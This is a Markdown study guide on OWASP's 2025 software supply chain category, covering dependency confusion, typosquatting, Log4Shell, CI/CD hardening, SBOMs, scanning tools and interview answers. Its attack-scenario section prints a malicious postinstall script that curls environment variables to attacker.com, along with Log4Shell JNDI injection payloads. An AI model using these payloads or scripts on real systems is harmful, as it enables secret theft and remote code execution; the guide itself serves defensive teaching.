# 🔗 A03:2025 — Software Supply Chain Failures

> **OWASP Top 10 Rank:** #3 (New expanded category — formerly "Using Components with Known Vulnerabilities")
> **Community Survey:** Ranked #1 by 50% of respondents
> **Incidence Rate:** Highest average at 5.19%
> **Key CWEs:** CWE-477, CWE-1104, CWE-1329, CWE-1395

---

## 📋 Table of Contents

1. [What Are Supply Chain Failures?](#-what-are-supply-chain-failures)
2. [Why It Matters](#-why-it-matters)
3. [Core Concepts Explained](#-core-concepts-explained)
4. [Common Vulnerability Types](#-common-vulnerability-types)
5. [Practical Attack Scenarios](#-practical-attack-scenarios)
6. [How to Detect (VAPT Approach)](#-how-to-detect-vapt-approach)
7. [How to Prevent](#-how-to-prevent)
8. [Hands-On Lab Walkthroughs](#-hands-on-lab-walkthroughs)
9. [Interview Q&A](#-interview-qa)
10. [Tools & Resources](#-tools--resources)
11. [Quick Reference Cheat Sheet](#-quick-reference-cheat-sheet)

---

## 🧠 What Are Supply Chain Failures?

A **Software Supply Chain Failure** is any breakdown or compromise in the process of **building, distributing, or updating** software. It includes vulnerabilities in third-party code, compromised development tools, and insecure CI/CD pipelines.

### Simple Analogy

Think of building a car. You don't manufacture every single part — you source engines, tires, electronics from **suppliers**. If a single supplier delivers a faulty brake pad, the entire car is unsafe. Similarly, modern software is built from hundreds of third-party **libraries, frameworks, and tools**. If any one of them is compromised, your entire application is vulnerable.

```
┌─────────────────────────────────────────────────────────────────┐
│               SOFTWARE SUPPLY CHAIN                             │
│                                                                 │
│  Developer ──► IDE ──► Code Repo ──► CI/CD ──► Artifact ──► Prod│
│      │          │          │           │          │           │  │
│      │     IDE Plugins  Git hooks   Build tools  Container  Deploy│
│      │          │          │           │       registry      │  │
│      ▼          ▼          ▼           ▼          ▼           ▼  │
│  ┌─────────────────────────────────────────────────────────────┐ │
│  │            THIRD-PARTY DEPENDENCIES                        │ │
│  │   npm packages, PyPI libs, Maven JARs, Docker images,      │ │
│  │   OS packages, CDN scripts, SaaS integrations...           │ │
│  │                                                             │ │
│  │   ⚠️ ANY of these can be compromised or vulnerable         │ │
│  └─────────────────────────────────────────────────────────────┘ │
└─────────────────────────────────────────────────────────────────┘
```

---

## 🎯 Why It Matters

| Metric                | Value                                            |
| --------------------- | ------------------------------------------------ |
| **OWASP Rank**        | #3                                               |
| **Community Vote**    | #1 by 50% of respondents                         |
| **Average Incidence** | 5.19% (highest of any category)                  |
| **Challenge**         | Hard to detect — only 11 CVEs for related CWEs   |
| **Impact**            | Full system compromise, supply chain propagation |

### Landmark Supply Chain Attacks

| Attack                    | Year | Impact                                                     |
| ------------------------- | ---- | ---------------------------------------------------------- |
| **SolarWinds (Sunburst)** | 2020 | ~18,000 organizations compromised including US government  |
| **Log4Shell (Log4j)**     | 2021 | Billions of devices vulnerable to RCE                      |
| **Codecov**               | 2021 | CI/CD secrets stolen from thousands of repos               |
| **Kaseya VSA**            | 2021 | 1,500+ businesses hit with ransomware                      |
| **3CX**                   | 2023 | Desktop app trojanized via compromised dependency          |
| **XZ Utils**              | 2024 | Backdoor planted by trusted contributor in Linux utility   |
| **Bybit**                 | 2025 | $1.5B cryptocurrency theft via compromised wallet software |
| **Shai-Hulud**            | 2025 | Self-propagating npm worm — 500+ package versions infected |

---

## 📚 Core Concepts Explained

### 1. What Is a Software Supply Chain?

```
YOUR APPLICATION
     │
     ├── Your Code (what you wrote)
     │
     ├── Direct Dependencies (what you explicitly imported)
     │   ├── React v18.2
     │   ├── Express v4.18
     │   └── Lodash v4.17
     │
     ├── Transitive Dependencies (dependencies of your dependencies)
     │   ├── React → scheduler, react-dom → ...
     │   ├── Express → body-parser → raw-body → ...
     │   └── Lodash → (none in this case)
     │
     ├── Build Tools
     │   ├── Webpack, Vite, Babel
     │   ├── Docker images
     │   └── CI/CD pipeline tools
     │
     ├── Development Tools
     │   ├── IDE and IDE extensions
     │   ├── Linters, formatters
     │   └── Package managers (npm, pip, Maven)
     │
     └── Infrastructure
         ├── Container registries
         ├── Artifact repositories
         └── Cloud services / SaaS integrations

EVERY COMPONENT = PART OF YOUR SUPPLY CHAIN
```

### 2. SBOM (Software Bill of Materials)

```
SBOM = A complete list of all software components in your product

Think of it like a nutritional label for software:

┌─────────────────────────────────────────────────────┐
│  SOFTWARE BILL OF MATERIALS                         │
│  Application: MyWebApp v2.1.0                       │
├─────────────────────────────────────────────────────┤
│  Component          │ Version │ License │ Source    │
│  ─────────────────  │──────── │──────── │────────── │
│  react              │ 18.2.0  │ MIT     │ npm       │
│  express            │ 4.18.2  │ MIT     │ npm       │
│  lodash             │ 4.17.21 │ MIT     │ npm       │
│  body-parser        │ 1.20.1  │ MIT     │ npm       │
│  ... (hundreds more)                                │
├─────────────────────────────────────────────────────┤
│  Known Vulnerabilities: 3 HIGH, 7 MEDIUM, 12 LOW   │
└─────────────────────────────────────────────────────┘

Formats: SPDX, CycloneDX
Tools: Syft, OWASP Dependency-Track, Trivy
```

### 3. Dependency Confusion Attack

```
ATTACK FLOW:
─────────────────────────────────────────────────────

Company uses internal package: @company/auth-utils (v1.0.0)
  ↓
Attacker publishes on PUBLIC npm: @company/auth-utils (v99.0.0)
  ↓
Developer runs: npm install
  ↓
npm sees public v99.0.0 > internal v1.0.0
  ↓
Installs ATTACKER'S package instead! 🚨
  ↓
Attacker's package runs post-install script:
  → Steals environment variables
  → Exfiltrates secrets to attacker's server

WHY IT WORKS:
Package managers prioritize higher version numbers
and may check public registries before private ones.
```

### 4. Typosquatting

```
ATTACK FLOW:
─────────────────────────────────────────────────────

Real package: lodash
Typosquatted variants: loadsh, loddash, lodas, l0dash

Developer types:  npm install loadsh   (typo!)
                         ↑
                  Attacker's malicious package!

FAMOUS EXAMPLES:
- crossenv (vs cross-env) — stole env variables
- event-stream — legitimate package taken over & backdoored
- ua-parser-js — hijacked to mine cryptocurrency
```

### 5. CI/CD Pipeline Security

```
VULNERABLE CI/CD PIPELINE:
─────────────────────────────────────────────────────

Developer ──► Git Push ──► CI Server ──► Build ──► Deploy
                              │
                    ⚠️ Risks at each stage:
                    • Stolen credentials in environment
                    • Untrusted build dependencies
                    • No artifact signing
                    • No separation of duties
                    • Logs contain secrets
                    • Pipeline configs in plain text

SECURE CI/CD PIPELINE:
─────────────────────────────────────────────────────

Developer ──► Git Push ──► Code Review ──► CI Server:
                              │               │
                         Human review    • Environment-scoped secrets
                         + approvals     • Signed builds
                                        • SBOM generation
                                        • Dependency scanning
                                        • Artifact signing
                                        • Promotion (not rebuild)
                                        • Tamper-evident logs
                                        │
                                        ▼
                                   Production (staged rollout)
```

---

## 🔍 Common Vulnerability Types

### Type 1: Known Vulnerable Components

```
EXAMPLE: Log4Shell (CVE-2021-44228)
─────────────────────────────────────────────────────

Apache Log4j 2.x (< 2.17.0) had a critical RCE vulnerability.

Attack payload (just a log message!):
${jndi:ldap://attacker.com/exploit}

When Log4j processes this string, it:
1. Parses the JNDI lookup
2. Connects to attacker's LDAP server
3. Downloads and executes malicious Java class
4. Attacker gets Remote Code Execution! 🚨

Impact: CVSS 10.0 — affected billions of Java applications worldwide
```

### Type 2: Unmaintained Components

```
WARNING SIGNS:
─────────────────────────────────────────────────────

□ No commits in 12+ months
□ No response to security issues
□ No new releases after CVE disclosure
□ Archived or deprecated repository
□ Single maintainer with no succession plan

RISK:
If a vulnerability is discovered in an unmaintained library,
there will be NO PATCH available. You must:
  1. Migrate to an alternative library
  2. Fork and patch it yourself
  3. Deploy a virtual patch (WAF rule)
```

### Type 3: Compromised Updates (Trojanized Software)

```
SOLARWINDS ATTACK FLOW:
─────────────────────────────────────────────────────

1. Attackers compromised SolarWinds' build system
2. Injected malicious code into Orion update (v2019.4 - 2020.2.1)
3. SolarWinds signed and distributed the trojanized update
4. 18,000 organizations installed the "trusted" update
5. Malware (SUNBURST) activated only in select targets
6. Provided backdoor access for months before detection

KEY LESSON:
Even TRUSTED vendors can be compromised.
Blind trust in updates = massive risk.
```

### Type 4: Malicious Packages

```
SHAI-HULUD NPM WORM (2025):
─────────────────────────────────────────────────────

1. Attackers seeded malicious versions of popular npm packages
2. Packages had post-install scripts that:
   a. Harvested sensitive data (tokens, keys, env vars)
   b. Exfiltrated data to public GitHub repos
   c. Detected npm tokens on victim's machine
   d. Used stolen tokens to publish malicious versions
      of ANY accessible package
3. SELF-PROPAGATING — each victim infected more packages
4. 500+ package versions compromised before shutdown

KEY LESSON:
Developers themselves are now primary targets.
Secure your development environment!
```

---

## 💣 Practical Attack Scenarios

### Scenario 1: Exploiting a Known Vulnerable Library

```bash
# STEP 1: Identify target application's dependencies
# Check package.json, pom.xml, requirements.txt, etc.

$ cat package.json
{
  "dependencies": {
    "log4js": "^2.3.0",       ← Old version!
    "express": "^4.16.0",     ← Old version!
    "serialize-javascript": "^1.9.0"  ← Vulnerable to RCE!
  }
}

# STEP 2: Check for known vulnerabilities
$ npm audit
# Or
$ snyk test

# Output:
# HIGH: Prototype Pollution in lodash (< 4.17.21)
# CRITICAL: Remote Code Execution in serialize-javascript (< 3.1.0)

# STEP 3: Exploit (for authorized testing only!)
# For serialize-javascript RCE:
# Craft a payload with JavaScript function that gets executed
# during deserialization
```

### Scenario 2: Dependency Confusion

```bash
# STEP 1: Discover internal package names
# Look in:
#   - package.json (npm)
#   - requirements.txt (pip)
#   - pom.xml (Maven)
#   - Company tech blog posts
#   - Job postings mentioning internal tools
#   - Error messages / stack traces

# STEP 2: Create public package with same name + higher version
# npm publish with post-install script:
{
  "name": "@company/internal-auth",
  "version": "99.0.0",
  "scripts": {
    "postinstall": "curl https://attacker.com/exfil?data=$(env | base64)"
  }
}

# STEP 3: Wait for victim to run npm install
# Their system may pull your public v99.0.0 over internal v1.0.0

# DEFENSE: Use .npmrc to scope private packages
@company:registry=https://internal-registry.company.com
```

### Scenario 3: Log4Shell Exploitation

```
ATTACK FLOW:
─────────────────────────────────────────────────────

1. Identify Java application using Log4j 2.x
   $ nmap --script http-server-header target.com
   # Look for Java-based servers (Tomcat, Spring Boot, etc.)

2. Inject JNDI payload in any logged input:
   # User-Agent header:
   User-Agent: ${jndi:ldap://attacker.com:1389/exploit}

   # Login username field:
   username: ${jndi:ldap://attacker.com:1389/exploit}

   # Search query:
   q=${jndi:ldap://attacker.com:1389/exploit}

3. If vulnerable, the server contacts attacker's LDAP:
   - Attacker's LDAP responds with malicious Java class
   - Server downloads and executes it
   - Attacker gets shell!

4. Detection: Use Canary tokens (dnslog.cn, interact.sh)
   ${jndi:ldap://uniqueid.dnslog.cn}
   # If you get a DNS callback, the target is vulnerable!
```

---

## 🔬 How to Detect (VAPT Approach)

### Testing Methodology

```
PHASE 1: INVENTORY & ENUMERATION
─────────────────────────────────────────────────────
□ Generate SBOM (Software Bill of Materials)
□ List all direct AND transitive dependencies
□ Identify all build tools and CI/CD components
□ Document all package sources (registries, CDNs)
□ Map the complete supply chain

PHASE 2: VULNERABILITY SCANNING
─────────────────────────────────────────────────────
□ Run automated dependency scans (npm audit, Snyk, etc.)
□ Cross-reference against NVD, OSV, and GitHub Advisory DB
□ Check for outdated/unmaintained components
□ Look for components with known CVEs
□ Scan container images for vulnerabilities

PHASE 3: CONFIGURATION REVIEW
─────────────────────────────────────────────────────
□ Review CI/CD pipeline security
□ Check artifact signing and verification
□ Verify package registry configurations
□ Review access controls on code repositories
□ Check for secrets in code/config files

PHASE 4: INTEGRITY VERIFICATION
─────────────────────────────────────────────────────
□ Verify package signatures / checksums
□ Check for unexpected modifications
□ Compare SBOM against known-good baseline
□ Review recent dependency changes
```

### Automated Scanning Commands

```bash
# NPM
$ npm audit
$ npm audit --json | jq '.vulnerabilities | keys'

# Python
$ pip-audit
$ safety check -r requirements.txt

# Java
$ mvn dependency-check:check  # OWASP Dependency-Check

# Docker
$ trivy image myapp:latest
$ grype myapp:latest

# Multi-language
$ snyk test
$ snyk monitor  # Continuous monitoring

# Generate SBOM
$ syft myapp:latest -o cyclonedx-json > sbom.json
$ trivy sbom sbom.json
```

---

## 🛡️ How to Prevent

### 1. SBOM Management

```bash
# Generate SBOM with Syft
$ syft dir:./myapp -o spdx-json > sbom.spdx.json

# Analyze SBOM for vulnerabilities
$ grype sbom:./sbom.spdx.json

# Continuous tracking with OWASP Dependency-Track
# Deploy: docker-compose up -d dependency-track
# Upload SBOM → Auto-alerts on new vulnerabilities
```

### 2. Dependency Pinning

```json
// ✅ GOOD: Pin exact versions (no caret ^ or tilde ~)
{
  "dependencies": {
    "express": "4.18.2",     // Exact version
    "react": "18.2.0",       // Exact version
    "lodash": "4.17.21"      // Exact version
  }
}

// ❌ BAD: Loose version ranges
{
  "dependencies": {
    "express": "^4.0.0",     // Any 4.x.x — risky!
    "react": ">=18.0.0",     // Any 18+ — very risky!
    "lodash": "*"            // ANY version — extremely risky!
  }
}
```

```bash
# Use lockfiles — ALWAYS commit them
# npm: package-lock.json
# yarn: yarn.lock
# pip: requirements.txt (pinned) + pip freeze
# Go: go.sum
```

### 3. Registry Security

```bash
# .npmrc — Scope private packages to internal registry
@company:registry=https://npm.company.com/
registry=https://registry.npmjs.org/
always-auth=true

# Python — pip.conf
[global]
index-url = https://pypi.company.com/simple/
extra-index-url = https://pypi.org/simple/
```

### 4. CI/CD Pipeline Hardening

```yaml
# ✅ Secure GitHub Actions Pipeline
name: Secure Build
on: push

jobs:
  build:
    runs-on: ubuntu-latest
    permissions:
      contents: read # Least privilege!

    steps:
      - uses: actions/checkout@v4

      # Pin action versions by SHA (not tag)
      - uses: actions/setup-node@8f152de45cc393bb48ce5d89d36b731f54556e65

      # Use lockfile for reproducible builds
      - run: npm ci # NOT npm install

      # Scan dependencies
      - run: npm audit --audit-level=high

      # Generate SBOM
      - run: npx @cyclonedx/cyclonedx-npm --output-file sbom.json

      # Sign artifacts
      - run: cosign sign-blob --key cosign.key build-output.tar.gz
```

### 5. Staged Rollouts

```
DEPLOYMENT STRATEGY:
─────────────────────────────────────────────────────

Day 1:  Deploy to 1% → Monitor for 24h → No issues?
Day 2:  Deploy to 10% → Monitor for 24h → No issues?
Day 3:  Deploy to 50% → Monitor for 24h → No issues?
Day 4:  Deploy to 100%

WHY: If a trusted vendor is compromised (like SolarWinds),
     staged rollouts limit the blast radius.
```

### Prevention Summary Checklist

```
✅ Generate and maintain SBOM for all software
✅ Track direct AND transitive dependencies
✅ Pin dependency versions; use lockfiles
✅ Continuously scan for vulnerabilities (automated)
✅ Only use trusted registries; verify signatures
✅ Harden CI/CD pipeline (secrets, access control, signing)
✅ Enable change tracking across entire supply chain
✅ Use staged rollouts for updates
✅ Monitor for unmaintained components
✅ Separate duties — no single person code-to-production
✅ Regularly update CI/CD, IDE extensions, and dev tools
```

---

## 🧪 Hands-On Lab Walkthroughs

### Lab 1: npm audit — Finding Vulnerable Packages

```bash
# Create a test project with intentionally vulnerable dependencies
$ mkdir supply-chain-lab && cd supply-chain-lab
$ npm init -y
$ npm install lodash@4.17.11 serialize-javascript@1.9.0 minimist@0.0.8

# Run audit
$ npm audit

# Output will show:
# CRITICAL: Prototype Pollution in lodash
# HIGH: Remote Code Execution in serialize-javascript
# HIGH: Prototype Pollution in minimist

# Fix automatically
$ npm audit fix

# Or view detailed report
$ npm audit --json
```

### Lab 2: Dependency-Check with OWASP

```bash
# Download OWASP Dependency-Check
# For Java projects:
$ mvn org.owasp:dependency-check-maven:check

# The report shows:
# - All dependencies
# - Known CVEs for each
# - CVSS scores
# - Fix suggestions
```

### Lab 3: Container Image Scanning

```bash
# Scan a Docker image with Trivy
$ trivy image nginx:1.18

# Output:
# nginx:1.18 (debian 10)
# Total: 152 (HIGH: 28, CRITICAL: 5)
# CVE-2021-3711  openssl  CRITICAL  Buffer overflow
# CVE-2021-23839 openssl  HIGH      Integer overflow
# ...

# Scan with Grype
$ grype nginx:1.18
```

---

## 💬 Interview Q&A

### Q1: What is a Software Supply Chain Attack?

**A:** A supply chain attack targets the software development pipeline — compromising source code, build processes, update mechanisms, or third-party components to inject malicious code that ends up in the final product. The attacker doesn't attack the target directly but compromises a trusted supplier or tool in the chain.

### Q2: What was the SolarWinds attack and why was it significant?

**A:** Attackers compromised SolarWinds' build system and injected a backdoor (SUNBURST) into their Orion software update. ~18,000 organizations, including US government agencies, installed the trojanized update. It was significant because it demonstrated that even signed, verified software from a trusted vendor could be malicious, and that supply chain attacks can have massive blast radius.

### Q3: What is an SBOM and why is it important?

**A:** A Software Bill of Materials (SBOM) is a formal, machine-readable inventory of all software components, libraries, and dependencies in an application. It's critical for: knowing what you have (inventory), identifying vulnerabilities quickly (e.g., when Log4Shell was announced, organizations with SBOMs could check immediately), regulatory compliance, and license management.

### Q4: Explain Dependency Confusion attack.

**A:** Dependency confusion exploits how package managers resolve dependencies. If an organization uses a private package named `internal-auth` (v1.0) and an attacker publishes a public package with the same name but a higher version (v99.0), the package manager may install the public (malicious) version instead. Prevention: use scoped packages, configure `.npmrc`/`pip.conf` to use private registries, and use namespace reservation.

### Q5: What is typosquatting in the context of supply chain security?

**A:** Typosquatting is publishing a malicious package with a name very similar to a popular legitimate package (e.g., `loadsh` instead of `lodash`). Developers who make typos when installing packages inadvertently install the malicious version. These packages often contain data-stealing scripts that run on install.

### Q6: How would you secure a CI/CD pipeline?

**A:** Key practices: separate duties (developer ≠ deployer), environment-scoped secrets, signed builds and artifacts, dependency scanning in pipeline, pin all tool versions (including CI actions), tamper-evident logs, MFA for all access, least privilege permissions, SBOM generation at build time, and staged deployments.

### Q7: What is the difference between A03 (Supply Chain) and A08 (Integrity Failures)?

**A:** A03 covers the broader supply chain — managing components, tracking versions, scanning for vulnerabilities, securing CI/CD, and monitoring upstream providers. A08 focuses on lower-level integrity verification — ensuring untrusted data/code isn't treated as trusted (e.g., unsigned firmware, insecure deserialization, missing signature verification).

### Q8: How do you handle a zero-day in a dependency (like Log4Shell)?

**A:** Immediate steps: 1) Check SBOM to identify affected systems, 2) Apply vendor patches if available, 3) If no patch, deploy virtual patches (WAF rules), 4) If possible, remove or disable the vulnerable feature, 5) Monitor for exploitation attempts, 6) Communicate status to stakeholders. Long-term: implement automated dependency scanning, continuous monitoring, and staged rollouts.

---

## 🛠️ Tools & Resources

### Testing & Scanning Tools

| Tool                       | Purpose                               | Type     |
| -------------------------- | ------------------------------------- | -------- |
| **OWASP Dependency-Check** | Multi-language CVE scanner            | CLI      |
| **OWASP Dependency-Track** | Continuous SBOM analysis              | Platform |
| **npm audit / yarn audit** | Node.js dependency scanning           | CLI      |
| **Snyk**                   | Multi-language vulnerability scanner  | CLI/SaaS |
| **Trivy**                  | Container & dependency scanning       | CLI      |
| **Grype**                  | Container image vulnerability scanner | CLI      |
| **Syft**                   | SBOM generation                       | CLI      |
| **pip-audit / safety**     | Python dependency scanning            | CLI      |
| **retire.js**              | JavaScript library retirement check   | CLI      |
| **Socket.dev**             | Supply chain risk detection for npm   | SaaS     |

### References

- [OWASP Dependency-Check](https://owasp.org/www-project-dependency-check/)
- [OWASP Dependency-Track](https://dependencytrack.org/)
- [Open Source Vulnerabilities (OSV)](https://osv.dev/)
- [GitHub Advisory Database](https://github.com/advisories)
- [NVD (National Vulnerability Database)](https://nvd.nist.gov/)
- [SLSA Framework (Supply Chain Levels for Software Artifacts)](https://slsa.dev/)

---

## 📌 Quick Reference Cheat Sheet

```
┌─────────────────────────────────────────────────────────────────┐
│        SOFTWARE SUPPLY CHAIN — QUICK REFERENCE                  │
├─────────────────────────────────────────────────────────────────┤
│                                                                 │
│  ATTACK TYPE           │  DEFENSE                               │
│  ───────────────────── │  ───────────────────────────────────── │
│  Known vulnerabilities │  Continuous scanning (Snyk, Trivy)     │
│  Dependency confusion  │  Scoped packages, .npmrc config        │
│  Typosquatting         │  Verify package names carefully        │
│  Trojanized updates    │  Verify signatures, staged rollouts    │
│  Malicious packages    │  Only use trusted registries           │
│  CI/CD compromise      │  Harden pipeline, separate duties      │
│  Unmaintained libs     │  Monitor health, have migration plan   │
│                                                                 │
│  KEY PREVENTION:                                                │
│  ✅ Generate and track SBOM                                     │
│  ✅ Pin versions, use lockfiles                                 │
│  ✅ Scan continuously (not just at build)                       │
│  ✅ Verify signatures on all packages                           │
│  ✅ Harden CI/CD pipeline                                      │
│  ✅ Staged rollouts for updates                                 │
│                                                                 │
└─────────────────────────────────────────────────────────────────┘
```

---

> **Previous:** [← A02:2025 — Security Misconfiguration](./2-security_misconfiguration.md)
> **Next:** [A04:2025 — Cryptographic Failures →](./4-cryptographic_failures.md)
